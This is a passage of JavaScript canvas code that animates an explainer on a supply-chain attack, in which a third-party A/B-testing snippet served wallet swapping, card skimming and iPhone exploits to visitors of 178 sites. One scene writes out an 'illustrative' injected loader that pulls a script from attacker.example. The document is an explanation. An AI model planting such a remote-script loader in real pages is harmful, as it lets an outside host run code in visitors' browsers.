    ctx.fillStyle = color; ctx.textAlign = "center"; ctx.textBaseline = "middle"; ctx.fillText(s, 0, 4);
    ctx.restore();
  }
  const HEX = "0123456789abcdef";
  const hexRow = (seed, n) => { let s = ""; for (let i = 0; i < n; i++) s += (i && i % 4 === 0 ? " " : "") + HEX[Math.floor(rnd(seed + i * 3.1) * 16)]; return s; };

  // extra icons for this story
  function icon3(kind, cx, cy, s, color, a = 1) {
    ctx.save(); ctx.globalAlpha *= a; ctx.translate(cx, cy); ctx.scale(s, s);
    ctx.lineWidth = 5; ctx.strokeStyle = color; ctx.fillStyle = color; ctx.lineJoin = "round"; ctx.lineCap = "round";
    if (kind === "card") { rr(-64, -42, 128, 84, 12); ctx.stroke(); ctx.fillRect(-64, -22, 128, 12); ctx.fillRect(-44, 16, 36, 8); }
    if (kind === "bank") { ctx.beginPath(); ctx.moveTo(-60, -20); ctx.lineTo(0, -56); ctx.lineTo(60, -20); ctx.closePath(); ctx.stroke(); for (let i = 0; i < 4; i++) ctx.fillRect(-46 + i * 28, -10, 8, 48); ctx.fillRect(-62, 44, 124, 8); }
    if (kind === "route") { ctx.beginPath(); ctx.arc(0, 0, 22, 0, 7); ctx.stroke(); for (let i = 0; i < 3; i++) { const a = -Math.PI / 2 + (i - 1) * 0.9 + Math.PI / 2; ctx.beginPath(); ctx.moveTo(22, 0); ctx.lineTo(60, (i - 1) * 34); ctx.stroke(); } ctx.beginPath(); ctx.moveTo(-60, 0); ctx.lineTo(-22, 0); ctx.stroke(); }
    if (kind === "radar") { ctx.beginPath(); ctx.arc(0, 0, 54, 0, 7); ctx.stroke(); ctx.beginPath(); ctx.arc(0, 0, 30, 0, 7); ctx.stroke(); ctx.beginPath(); ctx.moveTo(0, 0); ctx.lineTo(38, -38); ctx.stroke(); }
    if (kind === "finger") { for (let i = 0; i < 4; i++) { ctx.beginPath(); ctx.ellipse(0, 6, 14 + i * 13, 22 + i * 14, 0, Math.PI * 1.05, Math.PI * 2.0); ctx.stroke(); } }
    if (kind === "reel") { rr(-66, -50, 132, 100, 14); ctx.stroke(); ctx.fillRect(-23, -50, 4, 100); ctx.fillRect(19, -50, 4, 100); }
    if (kind === "pin") { ctx.beginPath(); ctx.arc(0, -16, 26, Math.PI * 0.85, Math.PI * 2.15); ctx.lineTo(0, 46); ctx.closePath(); ctx.stroke(); ctx.beginPath(); ctx.arc(0, -16, 9, 0, 7); ctx.fill(); }
    if (kind === "ledger") { rr(-56, -64, 112, 128, 10); ctx.stroke(); for (let i = 0; i < 4; i++) ctx.fillRect(-36, -36 + i * 24, 72, 5); }
    ctx.restore();
  }
  // ---------- story kit ----------
  const TITLES = ["178 sites", "Betting brands", "Supply chain", "The way in", "Injection", "The payload", "1 · Wallet swap", "2 · Card skimmer", "3 · iPhones", "Scale", "Clean-up", "The lesson"];
  function strip(t, k) {
    label("one script, 178 sites · explained", 72, 112, C.t3);
    label(TITLES[k] || "", W - 72, 112, C.t2, 1, "right");
    ctx.fillStyle = "rgba(255,255,255,0.06)"; ctx.fillRect(72, 136, W - 144, 2);
    ctx.fillStyle = C.t2; ctx.fillRect(72, 136, (W - 144) * clamp(t / DUR), 2);
  }
  const SRC = (s, x, y, a = 1, align = "left") => chip("SOURCE · " + s, x, y, C.t2, "rgba(255,255,255,0.06)", a, align, 20);
  function icon4(kind, cx, cy, s, color, a = 1) {
    ctx.save(); ctx.globalAlpha *= a; ctx.translate(cx, cy); ctx.scale(s, s);
    ctx.lineWidth = 5; ctx.strokeStyle = color; ctx.fillStyle = color; ctx.lineJoin = "round"; ctx.lineCap = "round";
    if (kind === "cloud") { ctx.beginPath(); ctx.arc(-30, 10, 30, Math.PI * 0.5, Math.PI * 1.5); ctx.arc(0, -16, 36, Math.PI * 1.05, Math.PI * 1.95); ctx.arc(34, 8, 32, Math.PI * 1.5, Math.PI * 0.5); ctx.closePath(); ctx.stroke(); }
    if (kind === "eye") { ctx.beginPath(); ctx.moveTo(-64, 0); ctx.quadraticCurveTo(0, -56, 64, 0); ctx.quadraticCurveTo(0, 56, -64, 0); ctx.closePath(); ctx.stroke(); ctx.beginPath(); ctx.arc(0, 0, 18, 0, 7); ctx.fill(); }
    if (kind === "coin") { ctx.beginPath(); ctx.arc(0, 0, 40, 0, 7); ctx.stroke(); ctx.font = F.ui(700, 44); ctx.textAlign = "center"; ctx.textBaseline = "middle"; ctx.fillText("₿", 0, 3); }
    if (kind === "q") { ctx.font = F.num(150); ctx.textAlign = "center"; ctx.textBaseline = "middle"; ctx.fillText("?", 0, 8); }
    ctx.restore();
  }
  // tiny browser window
  function win(x, y, w, h, col, fill = C.s2) {
    rr(x, y, w, h, Math.min(10, h / 5)); ctx.fillStyle = fill; ctx.fill(); ctx.lineWidth = 2; ctx.strokeStyle = col; ctx.stroke();
    ctx.fillStyle = col; ctx.fillRect(x + 1, y + h * 0.28, w - 2, 1.5);
    const r = Math.max(1.5, Math.min(7, h * 0.06)); for (let i = 0; i < 3; i++) { ctx.beginPath(); ctx.arc(x + h * 0.14 + i * r * 2.6, y + h * 0.14, r, 0, 7); ctx.fill(); }
  }
  // payload progress row (scenes 5-8)
  const PAY = [["WALLET SWAP", "wallet"], ["CARD SKIM", "card"], ["iOS EXPLOITS", "phone"]];
  function payRow(t, active, a = 1) {
    if (a <= 0) return;
    const x0 = 72, w = 292, gap = 18, y = 200;
    PAY.forEach(([s, ic], i) => {
      const x = x0 + i * (w + gap), on = i === active, done = i < active;
      ctx.save(); ctx.globalAlpha *= a;
      rr(x, y - 34, w, 68, 34); ctx.fillStyle = on ? C.redDim : C.s2; ctx.fill();
      ctx.lineWidth = on ? 3 : 2; ctx.strokeStyle = on ? C.red : C.border; if (on) { ctx.shadowColor = C.redGlow; ctx.shadowBlur = 16; } ctx.stroke(); ctx.shadowBlur = 0;
      txt(String(i + 1), x + 34, y + 10, F.mono(500, 26), on ? C.red : done ? C.t2 : C.t3, "center");
      txt(s, x + 60, y + 9, F.mono(500, 22), on ? C.t1 : done ? C.t2 : C.t3, "left", 1, 1);
      ctx.restore();
    });
  }
  const hood = (x, y, s, a = 1, col = C.red) => { if (a <= 0) return; ctx.save(); ctx.globalAlpha *= a; icon2("hood", x, y, s, col); ctx.restore(); };
  function moveDot(x1, y1, x2, y2, k, col, glow, r = 10) { if (k <= 0 || k >= 1) return; dot(lerp(x1, x2, k), lerp(y1, y2, k), r, col, glow); }

  // ---------- scenes ----------
  const scenes = {
    // 0: one script -> 178 organisations' sites, Nov 16
    0(t) {
      const sc = pop(t, Math.min(0.2, Q.script - 0.3), 0.45);
      if (sc > 0) {
        ctx.save(); ctx.globalAlpha = clamp(sc);
        const bad = t > Q.malware;
        panel(300, 210, 480, 130, 30, 2, 1, bad ? C.red : C.acc);
        icon("code", 380, 278, 0.7, bad ? C.red : C.acc);
        txt("snippet.js", 450, 270, F.mono(500, 38), C.t1);
        txt("one third-party script", 450, 312, F.mono(400, 22), C.t3);
        ctx.restore();
      }
      // grid of 178 site windows
      const cols = 14, tw = 52, th = 38, gx = 62, gy = 46, x0 = 540 - (cols * gx - 10) / 2, y0 = 560;
      const nOn = Math.floor(178 * clamp((t - (Q.n178 - 0.35)) / 1.0));
      const red = seg(t, Q.malware - 0.2, Q.malware + 0.9);
      for (let i = 0; i < nOn; i++) {
        const c = i % cols, r = Math.floor(i / cols), x = x0 + c * gx, y = y0 + r * gy;
        const isRed = rnd(i * 3.3) < red * 1.05;
        win(x, y, tw, th, isRed ? C.red : "rgba(255,255,255,0.28)", isRed ? C.redDim : C.s2);
      }
      // pulse from script to grid
      if (t > Q.n178 - 0.4 && t < Q.n178 + 1.2) { const k = seg(t, Q.n178 - 0.4, Q.n178 + 1.2); ctx.beginPath(); ctx.arc(540, 340, 60 + k * 900, 0, 7); ctx.strokeStyle = `rgba(255,122,26,${0.5 * (1 - k)})`; ctx.lineWidth = 6; ctx.stroke(); }
      const n = pop(t, Q.n178 - 0.2, 0.4);
      if (n > 0) {
        const v = Math.round(178 * clamp((t - (Q.n178 - 0.35)) / 1.0));
        glowText(String(v), 540, 500, F.num(130), t > Q.malware ? C.red : C.acc, t > Q.malware ? C.redGlow : C.accGlow, clamp(n));
      }
      label("organisations' websites", 540, 1192, C.t2, seg(t, Q.n178 + 0.4, Q.n178 + 0.8), "center");
      const d = pop(t, Q.nov, 0.35);
      if (d > 0) { chip("16 NOV 2026", 72, 420, "#1a0c02", C.acc, clamp(d), "left", 24); }
      if (t > Q.malware) chip("MALWARE SERVED TO VISITORS", 540, 1240, "#fff", C.red, clamp(seg(t, Q.malware, Q.malware + 0.3)), "center", 22);
      SRC("REPORT URI · CMSWIRE · SOPHOS", 540, 1290, seg(t, Q.n178 + 0.5, Q.n178 + 0.9), "center");
    },
    // 1: betting brands on the list
    1(t, S) {
      // mini 178 grid at top, four tiles picked out
      const ga = pop(t, S.t0, 0.3);
      const cols = 30, x0 = 120, y0 = 250;
      const picks = [37, 61, 98, 140];
      for (let i = 0; i < 178; i++) {
        const c = i % cols, r = Math.floor(i / cols), x = x0 + c * 28.5, y = y0 + r * 26;
        const pi = picks.indexOf(i), lit = pi >= 0 && t > [Q.b1, Q.b2, Q.b3, Q.b4][pi] - 0.1;
        ctx.save(); ctx.globalAlpha = clamp(ga) * (lit ? 1 : 0.6);
        rr(x, y, 22, 18, 4); ctx.fillStyle = lit ? C.acc : C.redDim; ctx.fill(); ctx.strokeStyle = lit ? C.acc : "rgba(255,78,91,0.5)"; ctx.lineWidth = 1.5; ctx.stroke();
        ctx.restore();
      }
      label("178 organisations · incl. betting brands", 540, 440, C.t2, pop(t, S.t0 + 0.2, 0.3), "center");
      const names = [["Betsson", Q.b1], ["PokerStars", Q.b2], ["Tombola", Q.b3], ["Betfred", Q.b4]];
      names.forEach(([nm, at], i) => {
        const p = pop(t, at - 0.08, 0.35); if (p <= 0) return;
        const x = i % 2 ? 560 : 100, y = 500 + Math.floor(i / 2) * 330;
        ctx.save(); ctx.globalAlpha = clamp(p); ctx.translate(x + 210, y + 140); ctx.scale(lerp(1.25, 1, p), lerp(1.25, 1, p)); ctx.translate(-(x + 210), -(y + 140));
        panel(x, y, 420, 280, 30, 2, 1, C.red);
        win(x + 40, y + 40, 120, 86, "rgba(255,255,255,0.4)", C.s3);
        // red script line inside the mini page
        ctx.fillStyle = C.red; ctx.fillRect(x + 56, y + 96, 40 + 40 * (0.5 + 0.5 * Math.sin(t * 4 + i)), 6);
        txt(nm, x + 40, y + 190, F.ui(700, 50), C.t1);
        txt("site served the snippet", x + 40, y + 236, F.mono(400, 21), C.t3);
        ctx.restore();
        stamp("HIT", x + 330, y + 80, C.red, seg(t, at + 0.05, at + 0.35), -0.14, 34);
      });
      label("brand names in text only · no affiliation", 540, 1200, C.t3, pop(t, Q.b4, 0.3), "center");
      SRC("REPORT URI · POKERSTRATEGY · GAMBLING INSIDER", 540, 1262, pop(t, Q.b1, 0.4), "center");
    },
    // 2: supply chain — site not hacked; code rides in via Optimizely's script
    2(t, S) {
      const cdn = pop(t, Q.rode - 0.1, 0.4), pg = pop(t, S.t0 + 0.1, 0.4), sv = pop(t, Q.weren - 0.1, 0.4);
      // page
      if (pg > 0) {
        ctx.save(); ctx.globalAlpha = clamp(pg);
        panel(240, 560, 600, 420, 30, 2);
        win(240, 560, 600, 420, "rgba(255,255,255,0.18)", "rgba(0,0,0,0)");
        label("betting site page · example", 290, 650, C.t2, 1, "left");
        for (let i = 0; i < 3; i++) { rr(290, 690 + i * 50, 500 - i * 110, 22, 11); ctx.fillStyle = C.s4; ctx.fill(); }
        const hot = t > Q.opt;
        rr(280, 860, 520, 74, 16); ctx.fillStyle = hot ? C.redDim : C.s3; ctx.fill(); ctx.strokeStyle = hot ? C.red : C.border; ctx.lineWidth = hot ? 3 : 2; ctx.stroke();
        txt('<script src="…/snippet.js">', 540, 907, F.mono(500, 26), hot ? C.t1 : C.t2, "center");
        ctx.restore();
      }
      // site's own server: not the entry point
      if (sv > 0) {
        ctx.save(); ctx.globalAlpha = clamp(sv);
        panel(90, 1060, 400, 170, 26, 2, 1, null);
        icon2("server", 170, 1145, 0.55, C.t1);
        txt("Site's servers", 230, 1135, F.ui(600, 32), C.t1);
        txt("not the way in", 230, 1178, F.mono(400, 22), C.ok);
        icon("check", 440, 1100, 0.7, C.ok);
        ctx.restore();
        arrow(290, 1056, 380, 986, clamp(sv), "rgba(95,191,139,0.6)", 4, true, [10, 10]);
      }
      // Optimizely CDN
      if (cdn > 0) {
        ctx.save(); ctx.globalAlpha = clamp(cdn);
        panel(240, 230, 600, 200, 30, 2, 1, t > Q.opt ? C.red : null);
        icon4("cloud", 340, 330, 1.0, t > Q.opt ? C.red : C.t1);
        txt("Optimizely", 430, 320, F.ui(700, 46), C.t1);
        txt("A/B testing tool · its CDN", 430, 366, F.mono(400, 22), C.t3);
        ctx.restore();
        arrow(540, 436, 540, 850, seg(t, Q.opt - 0.1, Q.opt + 0.4), C.red, 5);
        if (t > Q.opt + 0.4) packet(540, 440, 540, 850, t, 0.9, C.red, C.redGlow, 3);
      }
      // testing tool explainer
      const ts = pop(t, Q.testing, 0.35);
      if (ts > 0) { chip("shows visitors page version A or B", 540, 500, C.t1, C.s4, clamp(ts), "center", 22); }
      // visitor receives it
      const vi = pop(t, Q.load, 0.35);
      if (vi > 0) {
        ctx.save(); ctx.globalAlpha = clamp(vi);
        panel(560, 1060, 360, 170, 26, 2, 1, C.red);
        icon("user", 640, 1150, 0.9, C.red);
        txt("Visitor", 710, 1135, F.ui(600, 32), C.t1); txt("runs it", 710, 1178, F.mono(400, 22), C.red);
        ctx.restore();
        arrow(700, 940, 740, 1050, clamp(vi), C.red, 5);
      }
      SRC("REPORT URI · BITSIGHT · POKERSTRATEGY", 540, 1272, seg(t, Q.opt, Q.opt + 0.4), "center");
    },
    // 3: flaw in the signup flow -> write access to customer projects
    3(t, S) {
      const a = pop(t, Q.attacker - 0.1, 0.4), f = pop(t, S.t0 + 0.1, 0.4);
      if (f > 0) {
        ctx.save(); ctx.globalAlpha = clamp(f); ctx.translate(0, lerp(30, 0, f));
        panel(380, 250, 560, 560, 34, 2, 1, t > Q.flaw ? C.red : null);
        label("optimizely account", 660, 312, C.t3, 1, "center");
        txt("Create account", 660, 386, F.ui(700, 44), C.t1, "center");
        ["email", "password"].forEach((s, i) => { rr(430, 430 + i * 120, 460, 84, 18); ctx.fillStyle = C.s3; ctx.fill(); ctx.strokeStyle = C.border; ctx.lineWidth = 2; ctx.stroke(); txt(s, 460, 482 + i * 120, F.mono(400, 26), C.t3); });
        const typ = seg(t, Q.exploited - 0.3, Q.flaw);
        txt("x@attacker.example".slice(0, Math.floor(typ * 18)), 600, 482, F.mono(400, 26), C.t1);
        txt("••••••••".slice(0, Math.floor(typ * 8)), 600, 602, F.mono(400, 26), C.t1);
        rr(430, 680, 460, 90, 45); ctx.fillStyle = C.acc; ctx.fill(); txt("Sign up", 660, 738, F.ui(700, 34), "#1a0c02", "center");
        ctx.restore();
        // crack
        const ck = seg(t, Q.flaw - 0.05, Q.flaw + 0.35);
        if (ck > 0) {
          ctx.save(); ctx.strokeStyle = C.red; ctx.lineWidth = 6; ctx.shadowColor = C.redGlow; ctx.shadowBlur = 20; ctx.beginPath();
          const pts = [[400, 640], [500, 610], [560, 660], [650, 600], [720, 650], [800, 590], [920, 630]], m = Math.max(1, Math.floor(ck * pts.length));
          ctx.moveTo(...pts[0]); for (let i = 1; i < m; i++) ctx.lineTo(...pts[i]); ctx.stroke(); ctx.restore();
          chip("FLAW IN SIGNUP FLOW", 660, 860, "#fff", C.red, clamp(ck * 2), "center", 24);
        }
      }
      if (a > 0) {
        ctx.save(); ctx.globalAlpha = clamp(a);
        panel(90, 380, 250, 300, 30, 2, 1, C.red);
        icon2("hood", 215, 500, 1.1, C.red);
        txt("Attacker", 215, 640, F.ui(600, 30), C.t1, "center");
        ctx.restore();
        arrow(345, 530, 420, 530, seg(t, Q.exploited - 0.2, Q.exploited + 0.2), C.red, 5);
      }
      // write access to customer projects
      const pj = seg(t, Q.signup, Q.signup + 0.5);
      if (pj > 0) {
        arrow(660, 900, 660, 950, pj, C.red, 5);
        ["project · site A", "project · site B", "project · site C"].forEach((s, i) => {
          const p = pop(t, Q.signup + 0.1 + i * 0.12, 0.3); if (p <= 0) return;
          ctx.save(); ctx.globalAlpha = clamp(p);
          const x = 110 + i * 290; rr(x, 980, 270, 120, 20); ctx.fillStyle = C.s3; ctx.fill(); ctx.strokeStyle = C.red; ctx.lineWidth = 2; ctx.stroke();
          icon("unlock", x + 50, 1045, 0.8, C.red); txt(s.split(" · ")[1], x + 92, 1036, F.ui(600, 28), C.t1); txt("write access", x + 92, 1072, F.mono(400, 20), C.t3);
          ctx.restore();
        });
        label("customer projects · example", 540, 1150, C.t3, pj, "center");
      }
      chip("CVE-2026-132224", 72, 205, C.t2, C.s3, pop(t, Q.flaw, 0.3), "left", 22);
      SRC("OPTIMIZELY VIA CMSWIRE · BITSIGHT", 540, 1262, seg(t, Q.says, Q.says + 0.4), "center");
    },
    // 4: code written into customers' custom JavaScript, served from Optimizely's own CDN
    4(t, S) {
      const ed = pop(t, S.t0 + 0.05, 0.4);
      if (ed > 0) {
        ctx.save(); ctx.globalAlpha = clamp(ed);
        panel(90, 220, 900, 560, 30, 1);
        ctx.fillStyle = C.s3; rr(90, 220, 900, 70, 30); ctx.fill(); ctx.fillRect(90, 260, 900, 30);
        for (let i = 0; i < 3; i++) dot(130 + i * 30, 255, 8, ["#FF5F57", "#FEBC2E", "#28C840"][i]);
        txt("Project JavaScript · custom code", 240, 265, F.mono(500, 24), C.t2);
        const L = [["1", "// runs on every page that loads the snippet", C.t3], ["2", "startExperiment('hero-banner');", C.t2], ["3", "", C.t2]];
        L.forEach(([n, s, c], i) => { txt(n, 130, 360 + i * 56, F.mono(400, 26), C.t3); txt(s, 180, 360 + i * 56, F.mono(400, 26), c); });
        const inj = ["// added by attacker", "const s = document.createElement('script');", "s.src = '//attacker.example/p.js';", "document.head.append(s);"];
        const k = seg(t, Q.wrote - 0.1, Q.custom + 0.5), total = inj.join("").length;
        let used = Math.floor(k * total);
        inj.forEach((s, i) => {
          const show = s.slice(0, Math.max(0, used)); used -= s.length; if (!show) return;
          const y = 360 + (i + 3) * 56;
          ctx.fillStyle = C.redDim; ctx.fillRect(120, y - 38, 840, 52);
          txt(String(i + 4), 130, y, F.mono(400, 26), C.red); txt(show, 180, y, F.mono(400, 26), i === 0 ? C.red : C.t1);
        });
        if (k > 0 && k < 1 && Math.floor(t * 4) % 2) ctx.fillRect(180, 360 + 3 * 56 - 26, 3, 30);
        label("illustrative code · not the real payload", 540, 760, C.t3, 1, "center");
        ctx.restore();
      }
      // CDN -> visitors
      const cd = pop(t, Q.visitors - 0.15, 0.4);
      if (cd > 0) {
        ctx.save(); ctx.globalAlpha = clamp(cd);
        panel(300, 830, 480, 130, 28, 2, 1, C.red);
        icon4("cloud", 380, 900, 0.75, C.red);
        txt("Optimizely CDN", 450, 892, F.ui(600, 34), C.t1);
        txt("trusted address", 450, 932, F.mono(400, 22), C.t3);
        ctx.restore();
        arrow(540, 790, 540, 826, clamp(cd), C.red, 4);
        for (let i = 0; i < 6; i++) {
          const p = pop(t, Q.straight - 0.2 + i * 0.1, 0.3); if (p <= 0) continue;
          const x = 120 + i * 140;
          ctx.save(); ctx.globalAlpha = clamp(p); win(x, 1080, 110, 80, C.red, C.redDim); ctx.restore();
          moveDot(540, 966, x + 55, 1076, ((t - Q.straight) * 1.2 + i * 0.17) % 1, C.red, C.redGlow, 8);
        }
        label("every visitor's browser", 540, 1205, C.t2, seg(t, Q.straight, Q.straight + 0.4), "center");
      }
      SRC("REPORT URI · BITSIGHT", 540, 1262, seg(t, Q.custom, Q.custom + 0.4), "center");
    },
    // 5: the turn — what did it do?
    5(t, S) {
      const q = pop(t, S.t0 + 0.05, 0.4);
      payRow(t, -1, q);
      const pulse = 0.85 + 0.15 * Math.sin(t * 6);
      if (q > 0) { ctx.save(); ctx.globalAlpha = clamp(q); ctx.translate(540, 560); ctx.scale(pulse * lerp(0.6, 1, q), pulse * lerp(0.6, 1, q)); ctx.shadowColor = C.redGlow; ctx.shadowBlur = 50; icon4("q", 0, 0, 2.2, C.red); ctx.restore(); }
      PAY.forEach(([s, ic], i) => {
        const p = pop(t, Q.what + i * 0.15, 0.35); if (p <= 0) return;
        const x = 120 + i * 300, y = 900;
        ctx.save(); ctx.globalAlpha = clamp(p);
        panel(x, y, 240, 240, 30, 2, 1, t > Q.actually ? C.red : null);
        if (ic === "phone") icon2("phone", x + 120, y + 105, 0.75, C.t1); else if (ic === "card") icon3("card", x + 120, y + 105, 0.9, C.t1); else icon("wallet", x + 120, y + 105, 0.9, C.t1);
        txt(String(i + 1), x + 120, y + 210, F.mono(500, 30), C.red, "center");
        ctx.restore();
      });
    },
    // 6: wallet address swap
    6(t, S) {
      payRow(t, 0);
      const p = pop(t, S.t0 + 0.1, 0.4);
      if (p > 0) {
        ctx.save(); ctx.globalAlpha = clamp(p);
        panel(90, 300, 900, 520, 32, 2);
        icon4("coin", 170, 380, 0.8, C.acc); txt("Crypto deposit", 230, 395, F.ui(700, 42), C.t1);
        label("example betting site", 230, 436, C.t3);
        txt("Send to this address:", 140, 520, F.mono(400, 26), C.t2);
        const sw = seg(t, Q.swapped + 0.1, Q.swapped + 0.8);
        const good = "0x7a3F 91c2 08Be 44d1 e21C", badA = "0xBAD0 5e17 c9a2 77f0 3d9E";
        let s = ""; for (let i = 0; i < good.length; i++) s += sw >= (i + 1) / good.length ? badA[i] : (sw > 0 && rnd(i + Math.floor(t * 30)) < 0.4 ? HEX[Math.floor(rnd(i * 7 + Math.floor(t * 30)) * 16)] : good[i]);
        const isBad = sw > 0.5;
        rr(130, 550, 820, 110, 20); ctx.fillStyle = isBad ? C.redDim : C.s3; ctx.fill(); ctx.strokeStyle = isBad ? C.red : C.border; ctx.lineWidth = isBad ? 3 : 2; ctx.stroke();
        txt(s, 540, 620, F.mono(500, 40), isBad ? C.red : C.t1, "center");
        txt(isBad ? "swapped in the page · attacker's address" : "the address the site meant to show", 540, 720, F.mono(400, 24), isBad ? C.red : C.t3, "center");
        txt("addresses are examples", 540, 790, F.mono(400, 20), C.t3, "center");
        ctx.restore();
      }
      // coins flow to attacker
      const fl = seg(t, Q.attk - 0.2, Q.attk + 0.3);
      if (fl > 0) {
        hood(760, 1060, 0.9, clamp(fl * 2));
        ctx.save(); ctx.globalAlpha = clamp(fl * 2); icon4("coin", 300, 1060, 1.1, C.acc); ctx.restore();
        arrow(380, 1060, 680, 1060, fl, C.red, 5);
        if (fl >= 1) packet(380, 1060, 680, 1060, t, 0.8, C.acc, C.accGlow, 3);
        txt("your crypto", 300, 1170, F.mono(400, 22), C.t2, "center", clamp(fl));
        txt("attacker's wallet", 760, 1170, F.mono(400, 22), C.red, "center", clamp(fl));
      }
      SRC("REPORT URI · BITSIGHT", 540, 1262, seg(t, Q.swapped, Q.swapped + 0.4), "center");
    },
    // 7: card skimmer
    7(t, S) {
      payRow(t, 1);
      const p = pop(t, S.t0 + 0.1, 0.4);
      const F3 = [["Card number", "4111 1111 1111 1111", Q.cardn], ["Expiry", "12 / 29", Q.expiry], ["Security code (CVV)", "•••", Q.sec]];
      if (p > 0) {
        ctx.save(); ctx.globalAlpha = clamp(p);
        panel(90, 290, 600, 640, 32, 2);
        icon3("card", 160, 360, 0.6, C.t1); txt("Pay by card", 220, 375, F.ui(700, 38), C.t1);
        label("example form · test card", 220, 414, C.t3);
        F3.forEach(([k, v, at], i) => {
          const y = 460 + i * 150, hot = t > at - 0.05;
          txt(k, 130, y + 20, F.mono(400, 22), C.t3);
          rr(130, y + 36, 520, 80, 16); ctx.fillStyle = hot ? C.redDim : C.s3; ctx.fill(); ctx.strokeStyle = hot ? C.red : C.border; ctx.lineWidth = hot ? 3 : 2; ctx.stroke();
          const typed = v.slice(0, Math.floor(v.length * clamp((t - S.t0 - 0.3 - i * 0.5) / 0.6)));
          txt(typed, 160, y + 88, F.mono(500, 32), C.t1);
        });
        ctx.restore();
      }
      // skimmer box
      const sk = pop(t, Q.skim - 0.1, 0.4);
      if (sk > 0) {
        ctx.save(); ctx.globalAlpha = clamp(sk);
        panel(730, 470, 240, 380, 28, 2, 1, C.red);
        hood(850, 580, 0.8);
        txt("skimmer", 850, 700, F.ui(600, 30), C.t1, "center");
        const got = F3.filter(([, , at]) => t > at + 0.4).length;
        txt(`${got}/3 fields`, 850, 760, F.mono(500, 26), C.red, "center");
        ctx.restore();
      }
      F3.forEach(([, , at], i) => moveDot(650, 536 + i * 150, 730, 600 + i * 70, seg(t, at, at + 0.4), C.red, C.redGlow, 9));
      const ex = pop(t, Q.forms, 0.4);
      if (ex > 0) { arrow(850, 860, 850, 1010, clamp(ex), C.red, 5); chip("sent to attacker.example", 640, 1060, "#fff", C.red, clamp(ex), "center", 22); }
      label("copied from forms as you type and submit", 540, 1180, C.t2, pop(t, Q.forms, 0.4), "center");
      SRC("REPORT URI · BITSIGHT · POKERSTRATEGY", 540, 1262, seg(t, Q.cardn, Q.cardn + 0.4), "center");
    },
    // 8: exploit kits sent to older iPhones; no evidence of success
    8(t, S) {
      payRow(t, 2);
      const ph = pop(t, S.t0 + 0.1, 0.4);
      if (ph > 0) {
        ctx.save(); ctx.globalAlpha = clamp(ph);
        icon2("phone", 300, 680, 2.6, C.t1);
        txt("iOS 18.6", 300, 650, F.num(44), C.t1, "center");
        txt("or earlier", 300, 700, F.mono(400, 24), C.t3, "center");
        ctx.restore();
      }
      const kt = seg(t, Q.kits - 0.4, Q.kits + 0.2);
      if (kt > 0) {
        ctx.save(); ctx.globalAlpha = clamp(kt * 2);
        panel(620, 360, 340, 220, 28, 2, 1, C.red); icon("box", 700, 470, 0.8, C.red);
        txt("exploit", 770, 460, F.ui(600, 32), C.t1); txt("kit", 770, 500, F.ui(600, 32), C.t1);
        ctx.restore();
        arrow(620, 560, 430, 640, kt, C.red, 5, true, [12, 10]);
        if (t < Q.though) { const r = (t * 1.5) % 1; ctx.beginPath(); ctx.arc(300, 680, 220 + r * 80, 0, 7); ctx.strokeStyle = `rgba(255,78,91,${0.5 * (1 - r)})`; ctx.lineWidth = 5; ctx.stroke(); }
      }
      const no = pop(t, Q.though - 0.05, 0.4);
      if (no > 0) {
        ctx.save(); ctx.globalAlpha = clamp(no);
        panel(560, 700, 420, 300, 30, 2, 1, null);
        icon("shield", 660, 850, 0.9, C.ok); icon("check", 660, 850, 0.6, C.ok);
        txt("No evidence", 730, 830, F.ui(700, 34), C.t1); txt("any attack", 730, 872, F.ui(700, 34), C.t1); txt("succeeded", 730, 914, F.ui(700, 34), C.ok);
        txt("per Hudson Rock, via Bitsight", 770, 970, F.mono(400, 18), C.t3, "center");
        ctx.restore();
      }
      label("some older iPhones and iPads were targeted", 540, 1180, C.t2, pop(t, Q.iph, 0.4), "center");
      SRC("REPORT URI · BITSIGHT", 540, 1262, seg(t, Q.iph, Q.iph + 0.4), "center");
    },
    // 9: 1,611 snippets checked, 188 infected
    9(t, S) {
      const cols = 41, sp = 21, x0 = 540 - (cols - 1) * sp / 2, y0 = 300;
      const c0 = Math.min(Q.checked - 0.2, S.t0 + 0.35), nChk = Math.floor(1611 * clamp((t - c0) / (Q.n1611 + 0.4 - c0)));
      const rk = seg(t, Q.n188 - 0.1, Q.n188 + 0.8);
      ctx.save();
      for (let i = 0; i < nChk; i++) {
        const c = i % cols, r = Math.floor(i / cols);
        const bad = rnd(i * 1.7 + 3) < 188 / 1611 && rk > rnd(i * 2.9);
        ctx.fillStyle = bad ? C.red : "rgba(255,255,255,0.28)";
        if (bad) { ctx.shadowColor = C.redGlow; ctx.shadowBlur = 8; } else ctx.shadowBlur = 0;
        ctx.beginPath(); ctx.arc(x0 + c * sp, y0 + r * sp, bad ? 7 : 5, 0, 7); ctx.fill();
      }
      ctx.restore();
      const a = pop(t, Q.n1611 - 0.2, 0.4);
      if (a > 0) {
        ctx.save(); ctx.globalAlpha = clamp(a);
        panel(90, 1150, 420, 100, 24, 2); txt(Math.min(1611, nChk).toLocaleString("en-US"), 130, 1220, F.num(54), C.t1); txt("snippets checked", 330, 1212, F.mono(400, 20), C.t3);
        ctx.restore();
      }
      const b = pop(t, Q.n188 - 0.1, 0.4);
      if (b > 0) {
        ctx.save(); ctx.globalAlpha = clamp(b);
        panel(570, 1150, 420, 100, 24, 2, 1, C.red); txt(String(Math.round(188 * clamp(rk * 1.3))), 610, 1220, F.num(54), C.red); txt("infected", 760, 1212, F.mono(400, 20), C.t3);
        ctx.restore();
      }
      label("one dot = one optimizely snippet · checked by report uri", 540, 255, C.t3, pop(t, S.t0 + 0.1, 0.3), "center");
      SRC("REPORT URI · CMSWIRE · BITSIGHT", 540, 1290, seg(t, Q.n1611, Q.n1611 + 0.4), "center");
    },
    // 10: same-day clean-up; ~$7,040 reached the attacker by evening
    10(t, S) {
      const tl = pop(t, S.t0 + 0.05, 0.4);
      const X = (h) => 120 + (h / 24) * 840, Y = 470;
      if (tl > 0) {
        ctx.save(); ctx.globalAlpha = clamp(tl);
        label("16 november 2026 · utc · per report uri", 540, 260, C.t2, 1, "center");
        ctx.fillStyle = C.s4; ctx.fillRect(120, Y - 3, 840, 6);
        [0, 6, 12, 18, 24].forEach((h) => { ctx.fillStyle = C.t3; ctx.fillRect(X(h) - 1, Y - 14, 2, 28); txt(String(h).padStart(2, "0") + ":00", X(h), Y + 56, F.mono(400, 20), C.t3, "center"); });
        const k = seg(t, S.t0 + 0.2, S.t0 + 1.6), h1 = 4 + 21 / 60, h2 = 23 + 11 / 60;
        const he = lerp(h1, h2, k);
